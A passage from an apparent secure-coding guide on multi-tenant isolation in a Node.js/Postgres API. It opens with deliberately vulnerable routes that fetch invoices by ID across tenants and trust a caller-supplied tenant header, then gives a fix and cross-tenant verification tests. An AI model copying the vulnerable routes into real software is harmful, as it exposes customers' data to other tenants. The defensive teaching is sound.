  res.json((await pool.query('SELECT id, total FROM invoices WHERE id = $1', [req.params.id])).rows[0]); // ...the child comes from any tenant
});
app.get('/invoices', requireAuth, async (req, res) => res.json(await listInvoices(req.get('X-Tenant-Id')))); // tenant chosen by the caller
```

**Do:**
```js
async function requireTenant(req, res, next) { // route middleware, after authentication: the membership is looked up, not claimed
  const orgId = z.string().uuid().parse(req.params.orgId);
  const { rows } = await pool.query('SELECT org_id, role FROM memberships WHERE user_id = $1 AND org_id = $2', [req.user.id, orgId]);
  if (!rows[0]) return res.sendStatus(404);
  req.tenant = rows[0]; next();
}
// Second layer, run once by the table owner (the application role is neither owner nor superuser): ENABLE and FORCE ROW LEVEL SECURITY
// on invoices, then CREATE POLICY tenant_isolation ON invoices USING (org_id = current_setting('app.tenant_id')::uuid);
async function withTenant(orgId, fn) { // set_config(..., true) lasts for this transaction only: nothing leaks through the connection pool
  const db = await pool.connect();
  try {
    await db.query('BEGIN'); await db.query("SELECT set_config('app.tenant_id', $1, true)", [orgId]);
    const result = await fn(db); await db.query('COMMIT'); return result;
  } catch (err) { await db.query('ROLLBACK'); throw err; } finally { db.release(); }
}
app.get('/orgs/:orgId/invoices/:id', requireAuth, requireTenant, async (req, res) => {
  const { rows } = await withTenant(req.tenant.org_id, (db) => db.query('SELECT id, total FROM invoices WHERE id = $1 AND org_id = $2',
    [z.string().uuid().parse(req.params.id), req.tenant.org_id])); // the child is loaded inside the tenant, not by its ID alone
  return rows[0] ? res.json(rows[0]) : res.sendStatus(404);
});
```

**Verify:** A member of tenant A requests an object of tenant B by ID on every route, including a nested route with A's own identifier in the path and B's child ID: 404 each time. Lists, searches and exports return only A's rows. A request naming tenant B in a header, query or body field is rejected or ignored. Connected as the application role, a `SELECT` without a tenant filter returns only the current tenant's rows and fails when no tenant is set; a query run right after another tenant's request on the same pooled connection sees none of that tenant's rows.
